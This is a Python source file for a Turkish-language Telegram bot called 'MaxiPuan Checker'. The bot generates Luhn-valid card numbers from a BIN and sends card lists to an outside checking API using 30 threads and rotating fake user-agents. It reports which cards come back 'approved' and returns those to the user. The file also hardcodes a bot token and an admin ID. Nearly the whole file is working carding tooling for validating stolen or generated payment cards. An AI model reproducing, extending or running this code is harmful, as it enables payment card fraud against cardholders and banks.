# -*- coding: utf-8 -*-
import os
import json
import time
import random
import threading
import requests
import telebot
from telebot import types

# ==============================
# CONFIG
# ==============================
BASE_DIR = os.path.dirname(os.path.abspath(__file__))
CONFIG_FILE = os.path.join(BASE_DIR, "config.json")
USERS_FILE = os.path.join(BASE_DIR, "users.json")
BANNED_FILE = os.path.join(BASE_DIR, "banned.json")

DEFAULT_CONFIG = {
    "admin_id": 8813958289,
    "bot_token": "9143029435:AAHzSwxFu99X8bpVb6qkZtxvalhnknpTNWI",
    "owner_tag": "@RagnarOwner",
    "thread_count": 30,
    "ua_pool_size": 10000
}

def load_json(path, default):
    if os.path.exists(path):
        try:
            with open(path, "r", encoding="utf-8") as f:
                return json.load(f)
        except Exception:
            return default
    return default

def save_json(path, data):
    with open(path, "w", encoding="utf-8") as f:
        json.dump(data, f, ensure_ascii=False, indent=2)

if not os.path.exists(CONFIG_FILE):
    save_json(CONFIG_FILE, DEFAULT_CONFIG)
CFG = load_json(CONFIG_FILE, DEFAULT_CONFIG)

ADMIN_ID = CFG["admin_id"]
BOT_TOKEN = CFG["bot_token"]
OWNER_TAG = CFG.get("owner_tag", "@RagnarOwner")
THREAD_COUNT = CFG.get("thread_count", 30)
UA_POOL_SIZE = CFG.get("ua_pool_size", 10000)
CARD_LENGTH = 16

bot = telebot.TeleBot(BOT_TOKEN, parse_mode=None)

# ==============================
# USER-AGENT POOL
# ==============================
def build_ua_pool(n=10000):
    browsers = ["Chrome", "Firefox", "Safari", "Edge", "Opera", "Vivaldi", "Brave"]
    platforms = [
        "Windows NT 10.0; Win64; x64",
        "Windows NT 11.0; Win64; x64",
        "Macintosh; Intel Mac OS X 10_15_7",
        "X11; Linux x86_64",
        "X11; Ubuntu; Linux x86_64",
        "Linux; Android 13",
        "Linux; Android 14",
        "iPhone; CPU iPhone OS 17_0 like Mac OS X",
    ]
    pool = []
    for _ in range(n):
        plat = random.choice(platforms)
        b = random.choice(browsers)
        maj = random.randint(90, 125)
        minr = random.randint(0, 6000)
        build = random.randint(0, 200)
        if b == "Firefox":
            ua = f"Mozilla/5.0 ({plat}; rv:{maj}.0) Gecko/20100101 Firefox/{maj}.0"
        elif b == "Safari":
            ua = f"Mozilla/5.0 ({plat}) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/{maj}.{minr} Safari/605.1.15"
        else:
            ua = f"Mozilla/5.0 ({plat}) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/{maj}.0.{minr}.{build} Safari/537.36"
        pool.append(ua)
    return pool

UA_POOL = build_ua_pool(UA_POOL_SIZE)
print(f"[UA] {len(UA_POOL)} user-agent hazırlandı.")

def random_headers():
    return {
        "User-Agent": random.choice(UA_POOL),
        "Accept": "*/*",
        "Accept-Language": "tr-TR,tr;q=0.9,en;q=0.8",
        "Connection": "keep-alive",
    }

# ==============================
# STATE
# ==============================
users = load_json(USERS_FILE, {})
banned = load_json(BANNED_FILE, [])

running_checks = {}
pending = {}          # {uid: {"type": "...", "data": {...}}}
user_locks = {}

def get_lock(uid):
    if uid not in user_locks:
        user_locks[uid] = threading.Lock()
    return user_locks[uid]

def ensure_user(uid, name=""):
    uid_s = str(uid)
    if uid_s not in users:
        users[uid_s] = {
            "id": uid, "tag": name, "limit": "Sinirsiz",
            "live": 0, "declined": 0, "total": 0
        }
        save_json(USERS_FILE, users)
    return users[uid_s]

def is_banned(uid): return uid in banned
def is_admin(uid): return uid == ADMIN_ID

# ==============================
# API (SADECE message)
# ==============================
API_URL = "https://ragnarapi.onrender.com?maxipuan?cc="

def check_card(card_str, timeout=25):
    try:
        url = f"{API_URL}{card_str}"
        r = requests.get(url, headers=random_headers(), timeout=timeout)
        txt = r.text.strip()
        try:
            j = r.json()
        except Exception:
            low = txt.lower()
            if "approved" in low:
                return True, txt
            return False, txt
        message = j.get("message", "")
        if not isinstance(message, str):
            message = str(message)
        low = message.lower()
        if "approved" in low:
            return True, message
        return False, message
    except Exception as e:
        return False, f"ERR: {e}"

# ==============================
# FORMAT
# ==============================
def normalize_card(raw, add_cvv=True):
    parts = [p.strip() for p in raw.split("|")]
    if len(parts) < 2: return None
    kart = parts[0]
    if not kart.isdigit() or len(kart) < 13: return None
    ay = parts[1].zfill(2) if parts[1].isdigit() else parts[1]
    yil = parts[2] if len(parts) >= 3 else "2026"
    if len(yil) == 2 and yil.isdigit():
        yil = "20" + yil
    if add_cvv:
        cvv = parts[3] if len(parts) >= 4 and parts[3].isdigit() else "000"
    else:
        cvv = parts[3] if len(parts) >= 4 else ""
    return f"{kart}|{ay}|{yil}|{cvv}"

# ==============================
# LUHN
# ==============================
def luhn_checksum(card_number: str) -> int:
    digits = [int(d) for d in card_number]
    odd = digits[-1::-2]
    even = digits[-2::-2]
    total = sum(odd)
    for d in even:
        d *= 2
        if d > 9:
            d -= 9
        total += d
    return total % 10

def luhn_complete(prefix: str, length: int = CARD_LENGTH) -> str:
    need = length - 1 - len(prefix)
    if need < 0:
        raise ValueError("BIN çok uzun")
    body = prefix + "".join(str(random.randint(0, 9)) for _ in range(need))
    check = (10 - luhn_checksum(body + "0")) % 10
    return body + str(check)

def generate_cards(bin_prefix, ay, yil, cvv, adet=10):
    bin_prefix = str(bin_prefix).strip()
    if not bin_prefix.isdigit():
        raise ValueError("BIN sadece rakam olmalı")
    if len(bin_prefix) >= CARD_LENGTH:
        raise ValueError(f"BIN en fazla {CARD_LENGTH-1} hane olmalı")
    ay = str(ay).zfill(2)
    if len(yil) == 2 and yil.isdigit():
        yil = "20" + yil
    cvv = str(cvv).zfill(3)[:3] if cvv else "000"
    cards = set()
    attempts = 0
    while len(cards) < adet and attempts < adet * 20:
        cards.add(f"{luhn_complete(bin_prefix, CARD_LENGTH)}|{ay}|{yil}|{cvv}")
        attempts += 1
    return list(cards)

# ==============================
# KEYBOARDS
# ==============================
def main_menu(uid):
    kb = types.InlineKeyboardMarkup(row_width=2)
    kb.add(
        types.InlineKeyboardButton("💳 MaxiPuan Checkle", callback_data="menu_check"),
        types.InlineKeyboardButton("👑 Owner", callback_data="menu_owner")
    )
    kb.add(
        types.InlineKeyboardButton("👤 Profilim", callback_data="menu_profile"),
        types.InlineKeyboardButton("📊 Istatistikler", callback_data="menu_stats")
    )
    kb.add(types.InlineKeyboardButton("🎲 Luhn Generator", callback_data="menu_gen"))
    if is_admin(uid):
        kb.add(types.InlineKeyboardButton("🛠 Admin Panel", callback_data="admin_panel"))
    return kb

def stop_kb(uid):
    kb = types.InlineKeyboardMarkup()
    kb.add(types.InlineKeyboardButton("⛔ DURDUR", callback_data=f"stop_{uid}"))
    return kb

def back_kb():
    kb = types.InlineKeyboardMarkup()
    kb.add(types.InlineKeyboardButton("🔙 Menü", callback_data="menu_main"))
    return kb

def cancel_gen_kb():
    kb = types.InlineKeyboardMarkup()
    kb.add(types.InlineKeyboardButton("❌ İptal", callback_data="gen_cancel"))
    return kb

# ==============================
# START
# ==============================
@bot.message_handler(commands=["start"])
def cmd_start(msg):
    uid = msg.from_user.id
    if is_banned(uid):
        bot.send_message(msg.chat.id, "🚫 Yasaklısın.")
        return
    name = f"@{msg.from_user.username}" if msg.from_user.username else msg.from_user.first_name
    ensure_user(uid, name)
    bot.send_message(msg.chat.id, f"👋 Selam {name}\n\nMenüden seç:", reply_markup=main_menu(uid))

@bot.callback_query_handler(func=lambda c: c.data == "menu_main")
def cb_menu_main(c):
    uid = c.from_user.id
    ensure_user(uid, c.from_user.username or "")
    bot.edit_message_text("📋 Menü:", c.message.chat.id, c.message.message_id, reply_markup=main_menu(uid))

@bot.callback_query_handler(func=lambda c: c.data == "menu_owner")
def cb_owner(c):
    bot.edit_message_text(f"👑 **Owner**\n\n{OWNER_TAG}",
                          c.message.chat.id, c.message.message_id, reply_markup=back_kb())

@bot.callback_query_handler(func=lambda c: c.data == "menu_profile")
def cb_profile(c):
    uid = c.from_user.id
    u = ensure_user(uid, c.from_user.username or "")
    txt = (f"👤 **Profilim**\n\n"
           f"🏷 Tag: {u['tag']}\n"
           f"🆔 ID: `{u['id']}`\n"
           f"⚡ Limit: {u['limit']}\n"
           f"✅ Live Sayı: {u['live']}\n"
           f"❌ Declined Sayı: {u['declined']}\n"
           f"📊 Toplam Check: {u['total']}")
    bot.edit_message_text(txt, c.message.chat.id, c.message.message_id, reply_markup=back_kb())

@bot.callback_query_handler(func=lambda c: c.data == "menu_stats")
def cb_stats(c):
    total_live = sum(v.get("live", 0) for v in users.values())
    total_dec = sum(v.get("declined", 0) for v in users.values())
    total_all = sum(v.get("total", 0) for v in users.values())
    txt = (f"📊 **Genel Istatistikler**\n\n"
           f"✅ Toplam Live: {total_live}\n"
           f"❌ Toplam Declined: {total_dec}\n"
           f"🔢 Toplam Check: {total_all}\n"
           f"👥 Kullanıcı Sayısı: {len(users)}")
    bot.edit_message_text(txt, c.message.chat.id, c.message.message_id, reply_markup=back_kb())

# ==============================
# GENERATOR - BUTONLA ADIM ADIM
# ==============================
@bot.callback_query_handler(func=lambda c: c.data == "menu_gen")
def cb_menu_gen(c):
    uid = c.from_user.id
    if is_banned(uid):
        bot.answer_callback_query(c.id, "🚫 Yasaklısın.", show_alert=True); return
    pending[uid] = {"type": "gen_step", "step": "bin", "data": {}}
    bot.edit_message_text(
        "🎲 **Luhn Generator**\n\n"
        "**1️⃣ BIN gönder**\n"
        "_(sadece rakam, 6-15 hane)_\n\n"
        "Örnek: `47434010`",
        c.message.chat.id, c.message.message_id,
        reply_markup=cancel_gen_kb()
    )

@bot.callback_query_handler(func=lambda c: c.data == "gen_cancel")
def cb_gen_cancel(c):
    uid = c.from_user.id
    pending.pop(uid, None)
    bot.edit_message_text("❌ Generator iptal edildi.",
                          c.message.chat.id, c.message.message_id,
                          reply_markup=back_kb())

def gen_prompt(step, chat_id, msg_id=None):
    prompts = {
        "bin": ("1️⃣ **BIN gönder**\n_(sadece rakam, 6-15 hane)_\n\nÖrnek: `47434010`"),
        "ay":  ("2️⃣ **Ay gönder**\n_(1-12)_\n\nÖrnek: `11`"),
        "yil": ("3️⃣ **Yıl gönder**\n_(2 veya 4 hane)_\n\nÖrnek: `28` veya `2028`"),
        "cvv": ("4️⃣ **CVV gönder**\n_(3 hane)_\n\nÖrnek: `000`"),
        "adet":("5️⃣ **Adet gönder**\n_(1-1000)_\n\nÖrnek: `50`"),
    }
    text = prompts[step]
    if msg_id:
        try:
            bot.edit_message_text(text, chat_id, msg_id, reply_markup=cancel_gen_kb())
        except Exception:
            bot.send_message(chat_id, text, reply_markup=cancel_gen_kb())
    else:
        bot.send_message(chat_id, text, reply_markup=cancel_gen_kb())

# ==============================
# CHECK AKIŞI
# ==============================
@bot.callback_query_handler(func=lambda c: c.data == "menu_check")
def cb_menu_check(c):
    uid = c.from_user.id
    if is_banned(uid):
        bot.answer_callback_query(c.id, "🚫 Yasaklısın.", show_alert=True); return
    if uid in running_checks:
        bot.answer_callback_query(c.id, "⚠️ Zaten çalışıyor.", show_alert=True); return
    pending[uid] = {"type": "check_input"}
    kb = types.InlineKeyboardMarkup()
    kb.add(types.InlineKeyboardButton("🔙 Menü", callback_data="menu_main"))
    bot.edit_message_text(
        "💳 **MaxiPuan Checkle**\n\n"
        "Kartları gönder. Format:\n"
        "`kart|ay|yil|cvv`\n\n"
        "• CVV yoksa otomatik `000` ekler\n"
        "• Yıl `26` ise `2026` yapar\n\n"
        "• Manuel yaz veya `.txt` dosya gönder.",
        c.message.chat.id, c.message.message_id, reply_markup=kb
    )

def generate_session(uid):
    return f"{uid}_{int(time.time())}"

# ==============================
# THREADED CHECK (30 THREAD)
# ==============================
def run_check(uid, chat_id, cards, session):
    lock = get_lock(uid)
    stop_ev = running_checks[uid]["stop"]
    u = ensure_user(uid, "")

    approved_list = []
    declined_list = []
    session_live = 0
    session_dec = 0
    processed = 0
    counter_lock = threading.Lock()

    status_msg = bot.send_message(
        chat_id,
        f"🔍 CHECK BAŞLADI\n\n"
        f"✅ Approved: 0\n"
        f"❌ Declined: 0\n"
        f"📊 Toplam: 0 / {len(cards)}",
        reply_markup=stop_kb(uid)
    )

    idx_counter = {"i": 0}
    idx_lock = threading.Lock()

    def worker():
        nonlocal session_live, session_dec, processed
        while True:
            if stop_ev.is_set():
                return
            with idx_lock:
                if idx_counter["i"] >= len(cards):
                    return
                i = idx_counter["i"]
                idx_counter["i"] += 1
            card = cards[i]

            ok, message = check_card(card)

            with counter_lock:
                processed += 1
                if ok:
                    session_live += 1
                    approved_list.append(message)
                    u["live"] = u.get("live", 0) + 1
                    try:
                        bot.send_message(chat_id, f"<tg-spoiler>{message}</tg-spoiler>", parse_mode="HTML")
                    except Exception:
                        try:
                            bot.send_message(chat_id, f"[SPOILER] {message}")
                        except Exception:
                            pass
                else:
                    session_dec += 1
                    declined_list.append(message)
                u["total"] = u.get("total", 0) + 1

    threads = []
    for _ in range(min(THREAD_COUNT, len(cards))):
        t = threading.Thread(target=worker, daemon=True)
        t.start()
        threads.append(t)

    start_time = time.time()
    last_edit = 0
    while any(t.is_alive() for t in threads):
        if stop_ev.is_set():
            break
        now = time.time()
        if now - last_edit >= 1.5:
            try:
                bot.edit_message_text(
                    f"🔍 CHECK BAŞLADI\n\n"
                    f"✅ Approved: {session_live}\n"
                    f"❌ Declined: {session_dec}\n"
                    f"📊 Toplam: {processed} / {len(cards)}",
                    chat_id, status_msg.message_id,
                    reply_markup=stop_kb(uid)
                )
                last_edit = now
            except Exception:
                pass
        time.sleep(0.5)

    for t in threads:
        t.join(timeout=3)

    save_json(USERS_FILE, users)

    time.sleep(0.5)
    if approved_list:
        fn = f"{OWNER_TAG.replace('@','')}_Approved_{session}.txt"
        with open(fn, "w", encoding="utf-8") as f:
            f.write("\n".join(approved_list))
        with open(fn, "rb") as f:
            bot.send_document(chat_id, f, caption=f"✅ Approved ({len(approved_list)})")
        try: os.remove(fn)
        except: pass

    if declined_list:
        fn = f"{OWNER_TAG.replace('@','')}_Declined_{session}.txt"
        with open(fn, "w", encoding="utf-8") as f:
            f.write("\n".join(declined_list))
        with open(fn, "rb") as f:
            bot.send_document(chat_id, f, caption=f"❌ Declined ({len(declined_list)})")
        try: os.remove(fn)
        except: pass

    elapsed = time.time() - start_time
    try:
        bot.edit_message_text(
            f"✅ CHECK BİTTİ\n\n"
            f"✅ Approved: {session_live}\n"
            f"❌ Declined: {session_dec}\n"
            f"📊 Toplam: {processed}\n"
            f"⏱ Süre: {elapsed:.1f}s",
            chat_id, status_msg.message_id
        )
    except Exception:
        pass

    with lock:
        if uid in running_checks:
            del running_checks[uid]

def start_check(uid, chat_id, raw_cards, auto_cvv=True):
    cards = []
    for raw in raw_cards:
        c = normalize_card(raw, add_cvv=auto_cvv)
        if c:
            cards.append(c)
    if not cards:
        bot.send_message(chat_id, "❌ Geçerli kart yok.")
        return
    session = generate_session(uid)
    stop_ev = threading.Event()
    running_checks[uid] = {"stop": stop_ev, "session": session}
    t = threading.Thread(target=run_check, args=(uid, chat_id, cards, session), daemon=True)
    running_checks[uid]["thread"] = t
    t.start()

@bot.callback_query_handler(func=lambda c: c.data.startswith("stop_"))
def cb_stop(c):
    try:
        uid = int(c.data.split("_")[1])
    except Exception:
        return
    if uid in running_checks:
        running_checks[uid]["stop"].set()
        bot.answer_callback_query(c.id, "⛔ Durduruluyor...")
    else:
        bot.answer_callback_query(c.id, "Zaten durmuş.")

# ==============================
# MESAJ YAKALAMA (gen adımları + check input)
# ==============================
@bot.message_handler(content_types=["text", "document"])
def handle_input(msg):
    uid = msg.from_user.id
    chat_id = msg.chat.id
    if is_banned(uid): return

    state = pending.get(uid)
    if not state:
        return

    # ---- GENERATOR ADIMLARI ----
    if state.get("type") == "gen_step":
        if msg.document:
            bot.reply_to(msg, "❌ Bu adımda dosya değil, metin gönder.", reply_markup=cancel_gen_kb())
            return
        text = (msg.text or "").strip()
        step = state["step"]
        data = state["data"]

        if step == "bin":
            if not text.isdigit() or not (6 <= len(text) <= 15):
                bot.reply_to(msg, "❌ BIN 6-15 hane rakam olmalı. Tekrar gönder.", reply_markup=cancel_gen_kb())
                return
            data["bin"] = text
            state["step"] = "ay"
            gen_prompt("ay", chat_id)
            return

        if step == "ay":
            if not text.isdigit() or not (1 <= int(text) <= 12):
                bot.reply_to(msg, "❌ Ay 1-12 arası olmalı. Tekrar gönder.", reply_markup=cancel_gen_kb())
                return
            data["ay"] = text.zfill(2)
            state["step"] = "yil"
            gen_prompt("yil", chat_id)
            return

        if step == "yil":
            if not text.isdigit() or len(text) not in (2, 4):
                bot.reply_to(msg, "❌ Yıl 2 veya 4 hane olmalı. Tekrar gönder.", reply_markup=cancel_gen_kb())
                return
            yil = text
            if len(yil) == 2:
                yil = "20" + yil
            data["yil"] = yil
            state["step"] = "cvv"
            gen_prompt("cvv", chat_id)
            return

        if step == "cvv":
            if not text.isdigit() or len(text) not in (3, 4):
                bot.reply_to(msg, "❌ CVV 3-4 hane rakam olmalı. Tekrar gönder.", reply_markup=cancel_gen_kb())
                return
            data["cvv"] = text.zfill(3)[:3]
            state["step"] = "adet"
            gen_prompt("adet", chat_id)
            return

        if step == "adet":
            if not text.isdigit() or not (1 <= int(text) <= 1000):
                bot.reply_to(msg, "❌ Adet 1-1000 arası olmalı. Tekrar gönder.", reply_markup=cancel_gen_kb())
                return
            data["adet"] = int(text)

            # üret
            try:
                cards = generate_cards(data["bin"], data["ay"], data["yil"], data["cvv"], data["adet"])
            except Exception as e:
                pending.pop(uid, None)
                bot.send_message(chat_id, f"❌ Hata: {e}", reply_markup=back_kb())
                return

            if not cards:
                pending.pop(uid, None)
                bot.send_message(chat_id, "❌ Kart üretilemedi.", reply_markup=back_kb())
                return

            fn = f"{data['bin']}_{data['adet']}_{uid}.txt"
            with open(fn, "w", encoding="utf-8") as f:
                f.write("\n".join(cards))

            caption = (
                f"🎲 **Luhn Generator**\n\n"
                f"🔢 BIN: `{data['bin']}`\n"
                f"📅 {data['ay']}/{data['yil']}\n"
                f"🔑 CVV: `{data['cvv']}`\n"
                f"📦 Adet: {len(cards)}\n"
                f"📏 Uzunluk: {CARD_LENGTH} hane (Luhn)"
            )

            try:
                with open(fn, "rb") as f:
                    bot.send_document(chat_id, f, caption=caption, parse_mode="Markdown",
                                      reply_markup=back_kb())
            except Exception as e:
                bot.send_message(chat_id, f"❌ Dosya gönderilemedi: {e}", reply_markup=back_kb())
            try: os.remove(fn)
            except: pass

            pending.pop(uid, None)
            return

    # ---- CHECK INPUT ----
    if state.get("type") == "check_input":
        if msg.document:
            doc = msg.document
            if not doc.file_name.lower().endswith(".txt"):
                bot.reply_to(msg, "❌ Sadece .txt desteklenir.")
                return
            try:
                file_info = bot.get_file(doc.file_id)
                content = bot.download_file(file_info.file_path).decode("utf-8", errors="ignore")
                lines = [l.strip() for l in content.splitlines() if l.strip()]
                pending.pop(uid, None)
                start_check(uid, chat_id, lines)
            except Exception as e:
                bot.reply_to(msg, f"❌ Dosya okunamadı: {e}")
            return

        text = (msg.text or "").strip()
        lines = [l.strip() for l in text.splitlines() if "|" in l]
        if not lines:
            bot.reply_to(msg, "❌ Format: kart|ay|yil|cvv")
            return
        pending.pop(uid, None)
        start_check(uid, chat_id, lines)
        return

# ==============================
# ADMIN PANEL
# ==============================
def admin_menu():
    kb = types.InlineKeyboardMarkup(row_width=2)
    kb.add(
        types.InlineKeyboardButton("📊 Istatistikler", callback_data="adm_stats"),
        types.InlineKeyboardButton("🚫 Banla", callback_data="adm_ban"),
        types.InlineKeyboardButton("✅ Aç (Unban)", callback_data="adm_unban"),
        types.InlineKeyboardButton("📢 Duyuru", callback_data="adm_announce"),
        types.InlineKeyboardButton("👥 Kullanıcılar", callback_data="adm_users"),
        types.InlineKeyboardButton("🔙 Menü", callback_data="menu_main"),
    )
    return kb

@bot.callback_query_handler(func=lambda c: c.data == "admin_panel")
def cb_admin(c):
    if not is_admin(c.from_user.id):
        bot.answer_callback_query(c.id, "🚫 Yetkin yok.", show_alert=True); return
    bot.edit_message_text("🛠 **Admin Panel**", c.message.chat.id, c.message.message_id, reply_markup=admin_menu())

@bot.callback_query_handler(func=lambda c: c.data == "adm_stats")
def cb_adm_stats(c):
    if not is_admin(c.from_user.id): return
    total_live = sum(v.get("live", 0) for v in users.values())
    total_dec = sum(v.get("declined", 0) for v in users.values())
    total_all = sum(v.get("total", 0) for v in users.values())
    txt = (f"📊 **Admin Istatistik**\n\n"
           f"👥 Kullanıcı: {len(users)}\n"
           f"🚫 Banlı: {len(banned)}\n"
           f"✅ Live: {total_live}\n"
           f"❌ Declined: {total_dec}\n"
           f"🔢 Toplam: {total_all}\n"
           f"🟢 Aktif check: {len(running_checks)}")
    bot.edit_message_text(txt, c.message.chat.id, c.message.message_id, reply_markup=admin_menu())

@bot.callback_query_handler(func=lambda c: c.data == "adm_ban")
def cb_adm_ban(c):
    if not is_admin(c.from_user.id): return
    pending[c.from_user.id] = {"type": "admin_ban"}
    bot.edit_message_text("🚫 Banlanacak ID gönder:", c.message.chat.id, c.message.message_id, reply_markup=back_kb())

@bot.callback_query_handler(func=lambda c: c.data == "adm_unban")
def cb_adm_unban(c):
    if not is_admin(c.from_user.id): return
    pending[c.from_user.id] = {"type": "admin_unban"}
    bot.edit_message_text("✅ Açılacak ID gönder:", c.message.chat.id, c.message.message_id, reply_markup=back_kb())

@bot.callback_query_handler(func=lambda c: c.data == "adm_announce")
def cb_adm_announce(c):
    if not is_admin(c.from_user.id): return
    pending[c.from_user.id] = {"type": "admin_announce"}
    bot.edit_message_text("📢 Duyuru metnini gönder:", c.message.chat.id, c.message.message_id, reply_markup=back_kb())

@bot.callback_query_handler(func=lambda c: c.data == "adm_users")
def cb_adm_users(c):
    if not is_admin(c.from_user.id): return
    lines = []
    for k, v in list(users.items())[:30]:
        lines.append(f"`{v['id']}` {v.get('tag','')} L:{v.get('live',0)} D:{v.get('declined',0)}")
    txt = "👥 **Kullanıcılar**\n\n" + ("\n".join(lines) if lines else "Yok")
    bot.edit_message_text(txt, c.message.chat.id, c.message.message_id, reply_markup=admin_menu())

@bot.message_handler(func=lambda m: pending.get(m.from_user.id, {}).get("type", "").startswith("admin_"))
def handle_admin_input(msg):
    uid = msg.from_user.id
    if not is_admin(uid): return
    state = pending.get(uid, {})
    t = state.get("type")

    if t == "admin_ban":
        try:
            target = int(msg.text.strip())
            if target not in banned:
                banned.append(target); save_json(BANNED_FILE, banned)
            bot.reply_to(msg, f"🚫 Banlandı: {target}")
        except Exception:
            bot.reply_to(msg, "❌ Geçersiz ID")
    elif t == "admin_unban":
        try:
            target = int(msg.text.strip())
            if target in banned:
                banned.remove(target); save_json(BANNED_FILE, banned)
            bot.reply_to(msg, f"✅ Açıldı: {target}")
        except Exception:
            bot.reply_to(msg, "❌ Geçersiz ID")
    elif t == "admin_announce":
        text = msg.text
        sent = 0
        for k in list(users.keys()):
            try:
                bot.send_message(int(k), f"📢 **DUYURU**\n\n{text}"); sent += 1
            except Exception: pass
        bot.reply_to(msg, f"📢 Gönderildi: {sent}")
    pending.pop(uid, None)

# ==============================
# 25+ KOMUT
# ==============================
@bot.message_handler(commands=["menu"])
def cmd_menu(m): bot.send_message(m.chat.id, "📋 Menü:", reply_markup=main_menu(m.from_user.id))

@bot.message_handler(commands=["profil"])
def cmd_profil(m):
    u = ensure_user(m.from_user.id, m.from_user.username or "")
    bot.send_message(m.chat.id, f"👤 {u['tag']}\nID: `{u['id']}`\nLimit: {u['limit']}\nLive: {u['live']}\nDeclined: {u['declined']}\nToplam: {u['total']}")

@bot.message_handler(commands=["owner"])
def cmd_owner(m): bot.send_message(m.chat.id, f"👑 {OWNER_TAG}")

@bot.message_handler(commands=["ping"])
def cmd_ping(m): bot.reply_to(m, "🏓 Pong")

@bot.message_handler(commands=["id"])
def cmd_id(m): bot.reply_to(m, f"🆔 `{m.from_user.id}`")

@bot.message_handler(commands=["stats"])
def cmd_stats(m):
    total_live = sum(v.get("live", 0) for v in users.values())
    total_dec = sum(v.get("declined", 0) for v in users.values())
    total_all = sum(v.get("total", 0) for v in users.values())
    bot.send_message(m.chat.id, f"📊\n✅ Live: {total_live}\n❌ Declined: {total_dec}\n🔢 Toplam: {total_all}")

@bot.message_handler(commands=["admin"])
def cmd_admin(m):
    if not is_admin(m.from_user.id):
        bot.reply_to(m, "🚫 Yetkin yok."); return
    bot.send_message(m.chat.id, "🛠 Admin Panel", reply_markup=admin_menu())

@bot.message_handler(commands=["ban"])
def cmd_ban(m):
    if not is_admin(m.from_user.id): return
    parts = m.text.split()
    if len(parts) < 2: bot.reply_to(m, "Kullanım: /ban ID"); return
    try:
        t = int(parts[1])
        if t not in banned: banned.append(t); save_json(BANNED_FILE, banned)
        bot.reply_to(m, f"🚫 {t} banlandı")
    except Exception: bot.reply_to(m, "❌ Geçersiz")

@bot.message_handler(commands=["unban"])
def cmd_unban(m):
    if not is_admin(m.from_user.id): return
    parts = m.text.split()
    if len(parts) < 2: bot.reply_to(m, "Kullanım: /unban ID"); return
    try:
        t = int(parts[1])
        if t in banned: banned.remove(t); save_json(BANNED_FILE, banned)
        bot.reply_to(m, f"✅ {t} açıldı")
    except Exception: bot.reply_to(m, "❌ Geçersiz")

@bot.message_handler(commands=["duyuru"])
def cmd_duyuru(m):
    if not is_admin(m.from_user.id): return
    text = m.text.replace("/duyuru", "", 1).strip()
    if not text: bot.reply_to(m, "Kullanım: /duyuru mesaj"); return
    sent = 0
    for k in list(users.keys()):
        try:
            bot.send_message(int(k), f"📢 {text}"); sent += 1
        except Exception: pass
    bot.reply_to(m, f"📢 {sent} kişiye gönderildi")

@bot.message_handler(commands=["users"])
def cmd_users(m):
    if not is_admin(m.from_user.id): return
    bot.reply_to(m, f"👥 Kullanıcı: {len(users)}\n🚫 Banlı: {len(banned)}")

@bot.message_handler(commands=["live"])
def cmd_live(m):
    u = ensure_user(m.from_user.id, m.from_user.username or "")
    bot.reply_to(m, f"✅ Live: {u['live']}")

@bot.message_handler(commands=["declined"])
def cmd_declined(m):
    u = ensure_user(m.from_user.id, m.from_user.username or "")
    bot.reply_to(m, f"❌ Declined: {u['declined']}")

@bot.message_handler(commands=["total"])
def cmd_total(m):
    u = ensure_user(m.from_user.id, m.from_user.username or "")
    bot.reply_to(m, f"🔢 Toplam: {u['total']}")

@bot.message_handler(commands=["limit"])
def cmd_limit(m):
    u = ensure_user(m.from_user.id, m.from_user.username or "")
    bot.reply_to(m, f"⚡ Limit: {u['limit']}")

@bot.message_handler(commands=["help"])
def cmd_help(m):
    bot.send_message(m.chat.id,
        "📖 Komutlar:\n"
        "/start /menu /profil /owner /ping /id /stats\n"
        "/admin /ban /unban /duyuru /users\n"
        "/live /declined /total /limit /help\n"
        "/stop /status /version /owner_tag /resetstats")

@bot.message_handler(commands=["stop"])
def cmd_stop(m):
    uid = m.from_user.id
    if uid in running_checks:
        running_checks[uid]["stop"].set()
        bot.reply_to(m, "⛔ Durduruluyor...")
    else:
        bot.reply_to(m, "Aktif check yok.")

@bot.message_handler(commands=["status"])
def cmd_status(m):
    bot.reply_to(m, f"🟢 Aktif check: {1 if m.from_user.id in running_checks else 0}")

@bot.message_handler(commands=["version"])
def cmd_version(m): bot.reply_to(m, "🤖 MaxiPuan Checker v1.3 (30 Thread + Adım Adım Luhn)")

@bot.message_handler(commands=["owner_tag"])
def cmd_owner_tag(m): bot.reply_to(m, f"👑 {OWNER_TAG}")

@bot.message_handler(commands=["resetstats"])
def cmd_resetstats(m):
    if not is_admin(m.from_user.id): bot.reply_to(m, "🚫 Yetkin yok."); return
    for k in users:
        users[k]["live"] = 0; users[k]["declined"] = 0; users[k]["total"] = 0
    save_json(USERS_FILE, users)
    bot.reply_to(m, "♻️ İstatistikler sıfırlandı")

# ==============================
# RUN
# ==============================
if __name__ == "__main__":
    print(f"🤖 Bot başlıyor... Thread={THREAD_COUNT}, UA={len(UA_POOL)}, Kart={CARD_LENGTH} hane")
    bot.infinity_polling(skip_pending=True, timeout=30)